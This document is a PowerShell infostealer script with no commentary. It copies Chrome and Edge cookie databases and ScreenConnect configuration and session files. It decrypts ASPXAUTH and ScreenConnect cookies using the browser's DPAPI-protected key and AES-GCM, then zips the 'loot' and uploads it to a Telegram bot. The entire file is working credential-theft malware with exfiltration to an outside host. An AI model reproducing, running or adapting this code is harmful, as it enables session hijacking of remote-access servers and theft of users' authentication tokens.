$ErrorActionPreference = 'SilentlyContinue'
$L = "$env:TEMP\wd\loot"
$tmpd = "$env:TEMP\wd"
if (Test-Path $L) { Remove-Item $L -Recurse -Force }
New-Item -ItemType Directory -Path $L -Force | Out-Null

# load sqlite dlls
Add-Type -Path (Join-Path $tmpd 'sqlite-net.dll')

# whoami marker
Add-Content -Path (Join-Path $L 'whoami.txt') -Value ((whoami) + ' @ ' + $env:COMPUTERNAME)

# copy browser cookie DBs
$profiles = @(
  @{ p = (Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data\Default'); n = 'chrome' },
  @{ p = (Join-Path $env:LOCALAPPDATA 'Microsoft\Edge\User Data\Default'); n = 'edge' }
)
foreach ($pr in $profiles) {
  foreach ($c in @('Network\Cookies','Cookies')) {
    $src = Join-Path $pr.p $c
    if (Test-Path $src) {
      Copy-Item $src (Join-Path $L ("db_{0}_{1}" -f $pr.n, [IO.Path]::GetFileName($c))) -Force
    }
  }
}

# copy ScreenConnect config dirs
Get-ChildItem -Path $env:ProgramData -Filter 'ScreenConnect*' -Directory | ForEach-Object {
  Get-ChildItem $_.FullName -Recurse -File -Force |
    Where-Object { $_.Name -match '\.(config|json|xml|txt|db|session)$' -or $_.Name -match 'ASPXAUTH|session|token|auth' } |
    Copy-Item -Destination $L -Force
}

# decrypt cookie rows
Get-ChildItem -Path $L -Filter 'db_*' -File | Where-Object { $_.Name -notmatch '\.(bak|plain)$' } | ForEach-Object {
  $db = $_
  $pdir = if ($db.Name -match 'chrome') { (Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data\Default') } else { (Join-Path $env:LOCALAPPDATA 'Microsoft\Edge\User Data\Default') }
  $key = $null
  $ls = Join-Path $pdir 'Local State'
  if (Test-Path $ls) {
    $j = Get-Content $ls -Raw | ConvertFrom-Json
    if ($j.os_crypt.encrypted_key) {
      $blob = [Convert]::FromBase64String($j.os_crypt.encrypted_key)
      if ($blob.Length -gt 5) { $blob = $blob[5..($blob.Length-1)] }
      try { $key = [System.Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'CurrentUser') } catch {}
    }
  }
  try {
    $cn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$($db.FullName);Read Only=True")
    $cn.Open()
    $cmd = $cn.CreateCommand()
    $cmd.CommandText = "SELECT host_key,name,value,hex(encrypted_value) FROM cookies WHERE name LIKE '%ASPXAUTH%' OR name LIKE '%.AspNet%' OR host_key LIKE '%screenconnect%';"
    $rd = $cmd.ExecuteReader()
    while ($rd.Read()) {
      $h_ = [string]$rd.GetValue(0); $n_ = [string]$rd.GetValue(1); $v_ = [string]$rd.GetValue(2); $x_ = [string]$rd.GetValue(3)
      $plain = $v_
      if (-not $plain -and $x_) {
        $enc = [byte[]]::new($x_.Length / 2)
        for ($i = 0; $i -lt $enc.Length; $i++) { $enc[$i] = [Convert]::ToByte($x_.Substring($i*2, 2), 16) }
        $pre = [Text.Encoding]::ASCII.GetString($enc[0..2])
        if (($pre -eq 'v10' -or $pre -eq 'v20') -and $key) {
          $nonce = $enc[3..14]; $tag = $enc[($enc.Length-16)..($enc.Length-1)]; $ct = $enc[15..($enc.Length-17)]
          try { $a = [System.Security.Cryptography.AesGcm]::new($key); $pt = New-Object byte[] $ct.Length; $a.Decrypt($nonce, $ct, $tag, $pt); $plain = [Text.Encoding]::UTF8.GetString($pt); $a.Dispose() } catch {}
        } else {
          try { $pt = [System.Security.Cryptography.ProtectedData]::Unprotect($enc, $null, 'CurrentUser'); $plain = [Text.Encoding]::UTF8.GetString($pt) } catch {}
        }
      }
      if ($plain) { Add-Content -Path (Join-Path $L 'aspxauth_plain.txt') -Value ("{0}`t{1}`t{2}" -f $h_, $n_, $plain) }
    }
    $rd.Close(); $cn.Close()
  } catch {}
}

# zip + send
Compress-Archive -Path (Join-Path $L '*') -DestinationPath (Join-Path $L 'loot.zip') -Force
Invoke-RestMethod -Uri ('https://api.telegram.org/bot' + $env:TOK + '/sendDocument') -Method Post -Form @{ chat_id = $env:CHAT; document = Get-Item (Join-Path $L 'loot.zip') } | Out-Null